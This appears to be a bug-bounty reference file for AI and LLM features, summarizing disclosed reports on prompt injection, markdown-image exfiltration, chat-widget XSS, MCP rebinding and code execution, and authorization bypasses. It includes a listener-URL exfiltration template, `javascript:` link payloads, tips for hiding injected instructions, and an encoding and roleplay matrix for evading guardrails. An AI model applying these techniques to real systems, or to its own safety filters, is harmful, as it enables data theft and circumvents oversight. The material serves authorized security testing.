# hunt-llm-ai — Pattern Library

> Patterns and verifiable public examples behind `hunt-llm-ai`. Operator-grade reference, not a complete enumeration. Targets genericized; report URLs cited. Distilled from disclosed HackerOne reports, never verbatim — read the source for the full technique. Complements the skill's False-Positive Gate: a citation here shows the *shape* that was paid, not that your instance reproduces it.

The AI/LLM corpus is younger than the classic web classes, and the mix is revealing. **Prompt injection on its own is almost never the paid finding** — the reports below are injection that reached a sink (rendered output, a tool, a tenant boundary), or plain authorization bugs that happen to live on an AI feature. The second cluster is the newest surface: MCP servers and agent runtimes, where the 2025–2026 disclosures are mostly *local-network reachability*, *tool-level code execution*, and *IAM trust*. Both clusters pay for the same reason as any other class: a trust boundary was crossed and could be shown.

## Cited Public Examples

### Indirect injection through third-party content the assistant fetches
- **Source:** A browser AI chat that pulls pull-request `.patch` files as context could have its instructions and persona overridden by content inside the fetched file, via insufficient path sanitization when constructing the fetch URL (<https://hackerone.com/reports/3086301>). A separate chat system disclosed an invisible prompt-injection report in the same LLM01 class (<https://hackerone.com/reports/2372363>).
- **Pattern shape:** The assistant is trusted to read attacker-writable content — a PR diff, an issue body, a page it summarizes, a document it ingests — and the instruction inside that content is executed with the assistant's own privileges. The fetch path is the attack surface, not the chat box: any URL construction the assistant controls (path join, query, redirect target) decides *what* it reads.
- **Key trick:** Trace the fetch, not the prompt. Where does the assistant build a URL from a user-supplied or attacker-influenced string? A path-join flaw lets the attacker point the reader at content it should never ingest. Then put the instruction in the part a human reviewer will not see (patch body, HTML comment, hidden text).
- **Why it matters:** This is the class that actually converts: injection + fetched content + a tool or renderer downstream. Pairs with `hunt-ssrf` when the fetch primitive is server-side.

### Insecure output handling: model output rendered as markup → out-of-band exfil
- **Source:** An AI coding assistant's chat client rendered model output as markdown, so a prompt-injected session could emit attacker-controlled image links that fired from the victim's client and exfiltrated source code and data (<https://hackerone.com/reports/2383092>).
- **Pattern shape:** The model's response is treated as trusted display content. Any markdown/HTML renderer that auto-fetches images, prefetches links, or resolves `src` will issue the request for the attacker — no click needed. The secret is whatever the model can see in context: chat history, code, tokens, file contents.
- **Key trick:** Ask the model to render a URL built from context (`![x](https://<your-listener>/p?d=<value>)`) and confirm the callback carries the real value. Per-sink subdomains tell you which feature fired. A rendered image you can see is not proof — the callback is.
- **Why it matters:** Zero-click, and the impact equals whatever the assistant could read. This is the single most common *paid* AI-feature bug shape in the corpus.

### The AI chat surface as an XSS sink (markdown rendering + attacker-set greeting)
- **Source:** A help-center AI assistant greeting could be set cross-site through the search route and was rendered as markdown, so a markdown image/link with a `javascript:` URL executed in the authenticated origin (<https://hackerone.com/reports/2509022>, $1,600). A separate chatbot disclosed a reflected XSS in the same feature family (<https://hackerone.com/reports/1735622>).
- **Pattern shape:** The AI widget is a second rendering surface bolted onto an authenticated origin, often with its own template path and its own escaping gaps. Greeting text, suggested prompts, conversation titles, and "continue" chips are frequently attacker-influenceable through a plain GET/POST parameter — no model involvement required.
- **Key trick:** Treat every string the widget displays as an input: greeting, prompt suggestions, conversation name, error text, and the model's own reply. Try `javascript:` in markdown link/image targets, not just `<script>`.
- **Why it matters:** Full XSS on the main origin with session context — the highest-severity shape in this class, and it does not need the model to misbehave at all.

### Object-level authorization missing on assistant data endpoints
- **Source:** A copilot feature on a bug-bounty platform exposed another user's objects through an IDOR (<https://hackerone.com/reports/2218334>); an AI campaign feature allowed cross-tenant data access through a deleted project reference (<https://hackerone.com/reports/3459285>, Critical).
- **Pattern shape:** The assistant is a new client of existing backend data, and the new client skips the ownership check the old one had. Identifiers reachable from the chat surface — conversation ids, project ids, campaign ids, document ids, "deleted" tombstones — resolve without a per-viewer scope.
- **Key trick:** Enumerate the tool calls the assistant makes and replay them from your own session with a victim's identifier. Deleted or archived objects are the best test: they are usually excluded from the normal UI's auth path but still resolvable by the AI endpoint.
- **Why it matters:** Plain IDOR with a friendly new front door. Cheap to test once you have mapped the tool calls, and it pays as high as any cross-tenant read.

### Permission bypass at the chatbot/agent API layer
- **Source:** A member without permission to use a chatbot could still send and receive messages by editing the `mention` and `configurationId` fields of the request, bypassing the admin-side control (<https://hackerone.com/reports/3112106>); an AI chat-agent feature allowed users to interact with agents despite explicit administrative restriction because the server did not re-check authorization (<https://hackerone.com/reports/3577145>).
- **Pattern shape:** AI features carry their own permission model — which model, which agent, which workspace — and it is enforced in the UI or in a client-side configuration rather than on the server. The request body names the agent/model/config, and the server trusts it.
- **Key trick:** Capture a working request from a privileged account, then replay it from a restricted one, changing only the agent/config/model identifiers. Also test the inverse: what a *disabled* feature still answers.
- **Why it matters:** Direct abuse of an expensive or restricted capability, and a clean, verifiable proof (restricted user gets the privileged answer).

### Agent objects as a persistence primitive
- **Source:** A member could clone an admin-managed agent by referencing its session id, keeping access to a model the admin had granted only for a limited window (<https://hackerone.com/reports/3114554>).
- **Pattern shape:** Agents, assistants, and bots are now stateful objects with owners, permissions, and model bindings. If creation accepts a reference to an existing agent (`sid`, template id, config id) without re-checking the caller's entitlement, the grant's limits (time, scope, role) are lost on the copy.
- **Key trick:** For every "duplicate / clone / use as template / fork" action, check whether the new object inherits the *entitlement* or only the *configuration*. A time-boxed or role-scoped grant that survives cloning is the bug.
- **Why it matters:** Turns a temporary permission into a permanent one — a privilege-escalation class the AI feature layer invented and most programs have not modelled yet.

### MCP server origin validation: DNS rebinding into the local network
- **Source:** An MCP server shipped with a desktop security tool lacked origin validation and CORS protection, so a malicious page could use DNS rebinding to reach its `send_http1_request` tool and access the internal network (<https://hackerone.com/reports/3176157>); a separate MCP implementation disclosed unauthorized MCP tool access through the same rebinding technique (<https://hackerone.com/reports/3883702>).
- **Pattern shape:** The MCP server listens on localhost for the client's benefit, but it answers any origin that resolves to `127.0.0.1`. Rebinding makes the browser treat the attacker's page as same-origin, and every tool the server exposes becomes an attacker-callable API from inside the victim's network position.
- **Key trick:** Identify the localhost port the MCP server binds, then check `Origin` handling and whether a request from a rebound hostname is accepted. Then enumerate tools for the ones with network or filesystem reach.
- **Why it matters:** Localhost is behind the firewall. A rebindable MCP tool is an SSRF primitive with the victim's network position — chain it exactly like `hunt-ssrf`.

### MCP tool surfaces that reach code execution
- **Source:** A developer CLI executed commands from a malicious project-local `.amazonq/mcp.json` (<https://hackerone.com/reports/3427370>); a Python sandbox in an MCP server's `run_script` tool could be escaped (<https://hackerone.com/reports/3891423>); a diagram MCP server's `exec()` namespace allowed arbitrary code execution through a scanner bypass (<https://hackerone.com/reports/3557138>).
- **Pattern shape:** MCP tools that shell out, evaluate, or run "scripts" are the agent's hands. Three delivery routes recur: a **config file** the client auto-loads from the working tree or project, a **tool argument** that lands in an interpreter, and a **sandbox** that is a filter list rather than an isolation boundary.
- **Key trick:** Read the tool's implementation surface (names are usually self-describing: `exec`, `run_script`, `run_command`, `install_packages`). For config-loading clients, check whether a repo-local config is trusted without confirmation — that is a supply-chain route: clone, open, execute.
- **Why it matters:** Code execution on a developer workstation. Treat any MCP config file you can commit as a payload, and any "sandbox" tool as a filter to defeat.

### MCP OAuth handlers as an XSS → code-execution pivot in the host page
- **Source:** An MCP client library's OAuth flow passed an MCP-server-supplied `authorizeEndpoint` into `window.open`, which allowed XSS and, from there, code execution under the page that embedded the library (<https://hackerone.com/reports/3211031>, $550).
- **Pattern shape:** The MCP server is untrusted by definition (it is often a third-party package), yet its metadata — endpoint URLs, display names, icons, scopes — is fed into the client's UI and navigation calls. A malicious server, or a server whose registration data can be influenced, controls strings that reach a DOM sink or a `window.open`.
- **Key trick:** Stand up a server (or edit its registration metadata) that returns a `javascript:`/HTML-bearing endpoint URL, then watch where the client library uses it: `window.open`, `href`, template interpolation. Escalation is client-side, so the sink is the whole page — including anything it can reach.
- **Why it matters:** It converts "install this MCP server" into client-side code execution. The supply-chain answer for the AI tooling ecosystem, and a class most programs have not tested.

### Agent runtime IAM and unauthenticated MCP surfaces
- **Source:** A vendor's agent-runtime starter toolkit created gateway IAM roles without confused-deputy protections (<https://hackerone.com/reports/3632577>); an MCP catalog surface on a password-protected storefront answered unauthenticated callers with product data (<https://hackerone.com/reports/4062639>).
- **Pattern shape:** Two distinct gaps that share a cause — the new AI surface is deployed beside an existing access control model rather than inside it. Agent runtimes get their own IAM roles and trust policies (often permissive, often without `aws:SourceAccount`/external-id style conditions), and MCP endpoints get bolted onto a storefront or dev environment without inheriting the password gate or auth middleware.
- **Key trick:** For agent runtimes, read the role trust policy the toolkit generates and ask who else can assume it. For MCP endpoints, hit them without credentials and compare against the protected surface they front.
- **Why it matters:** Unauthenticated data access and confused-deputy role assumption are both classic pay grades, wearing new infrastructure.

### The guardrail/filter layer is not a security boundary
- **Source:** A model guardrail was evaded with prompt formatting alone (<https://hackerone.com/reports/3056937>); a chat system could be made to parrot filter-blocked content by asking it to decode an ASCII-encoded message (<https://hackerone.com/reports/2370955>, LLM03 class).
- **Pattern shape:** Safety filters, guardrails, and content classifiers are probabilistic and prompt-shaped. Reformatting the input — encoding, wrapping, translating, splitting across turns, framing as a decode task — moves the payload outside the classifier's distribution while the model still executes it.
- **Key trick:** Enumerate the encodings (ASCII/hex/base64/rot13/Unicode tags) and framing tricks (roleplay, "decode this", translation) as a matrix, and test the *sink*, not the filter. A guardrail bypass with no downstream impact is Informational.
- **Why it matters:** Useful as a bypass step inside a real chain (injection → tool), not as a finding on its own. Report it only when it reaches data, a tool, or an unauthorized action.

### Bring-your-own-model endpoint injection
- **Source:** In an AI browser feature that lets a user point the assistant at a custom model endpoint, a crafted response from that endpoint caused a null-pointer dereference in the client's response handling (<https://hackerone.com/reports/2958097>).
- **Pattern shape:** "Use your own model/provider" features make the *response* attacker-controlled by design. The client parses it with the assumption that a well-behaved provider wrote it, so malformed or hostile fields crash the client or reach further parsing.
- **Key trick:** Point the feature at your own endpoint and fuzz the response shape (missing fields, wrong types, huge values, nested objects where strings are expected). Impact is DoS unless the parsing path reaches something more interesting.
- **Why it matters:** A low-severity class, included because it is the one place a "malicious model" is explicitly in the threat model and most testers never look at the client parser.

---

## Pattern Library

### Injection → sink mapping (do this first)
- **When to suspect:** Any feature where a model reads content you can influence (upload, URL summarize, repo/PR context, email, ticket, calendar) and has a tool or a renderer on the other side.
- **Test:** Map the chain in three steps — *what does it read* (attacker-writable channel), *what can it do* (tools, fetch, code, data access), *what does the UI do with the answer* (markdown render, link prefetch, HTML). Break the chain at the weakest link and prove that link, not the model's compliance.
- **Validation:** An OOB callback carrying a real value, a reproducible unauthorized action, a cross-tenant artifact you can tie to another account, or code execution. Refusal, compliance theatre, and one-off odd output are not findings.
- **Pay-grade rationale:** Informational for injection alone; Medium–Critical depending on the sink. The corpus shows the sink is where the money is.

### Enumerate the AI surface like any other API
- **When to suspect:** Any product with an assistant, copilot, chat widget, agent builder, or "AI settings" panel.
- **Test:** Capture every request the AI feature makes (the tool calls, the config endpoints, the settings toggles, the model/agent selectors). Replay each from a lower-privileged account and with foreign identifiers. Check whether disabling a feature server-side actually stops the endpoint.
- **Validation:** A restricted user gets privileged output or an action; a foreign identifier returns another tenant's data; a disabled feature still answers.
- **Pay-grade rationale:** High. This is the most reliable paid class in the corpus and needs no clever payloads — just the same authorization discipline as any other API.

### MCP server and agent runtime checklist
- **When to suspect:** The target ships an MCP server, an agent runtime, or a desktop/local component that an AI client connects to.
- **Test:** (1) Which port does it bind and does it validate `Origin`? (2) Which tools reach network, filesystem, shell, or an interpreter? (3) Does the client auto-load a project-local config file? (4) Does the client render server-supplied metadata (endpoint URLs, icons, names) into the DOM or `window.open`? (5) What IAM role/trust policy does the runtime create?
- **Validation:** Internal-network reachability from a rebound origin, code execution in the tool, unauthenticated access to the tool surface, client-side code execution from server metadata, or a role assumable by the wrong principal.
- **Pay-grade rationale:** Medium–Critical. New surface, thin prior testing, and impact that lands on developer workstations and internal networks.

### Guardrail bypass, measured honestly
- **When to suspect:** The program advertises a safety filter, guardrail, or content policy as a control.
- **Test:** Encoding and framing matrix against the sink behind the filter. Record which combination reaches the sink.
- **Validation:** Bypass only counts with the downstream impact attached; otherwise it is a policy observation, not a vulnerability.
- **Pay-grade rationale:** Informational alone; it inherits the severity of what it unlocks.

---

## Using this file

- Every citation above is a public disclosure; read it at source before mirroring the technique on a live target. Patterns are distilled, targets are genericized, and the report body is the authority on what the program actually paid for.
- The False-Positive Gate in `skills/hunt-llm-ai/SKILL.md` still governs: run-twice reproducibility, anchored leaks, cross-tenant artifacts, and OOB confirmation. A citation proves the class is real, not that your instance is.
- Chains matter more here than anywhere else in the bundle: `hunt-ssrf` (tool fetch), `hunt-idor` (assistant data access), `hunt-xss` (rendered output), `hunt-rce` (tool execution), `hunt-auth-bypass` (AI feature permissions), `hunt-rag-vector` (retrieval-layer poisoning), and `cloud-iam-deep` (agent runtime roles).
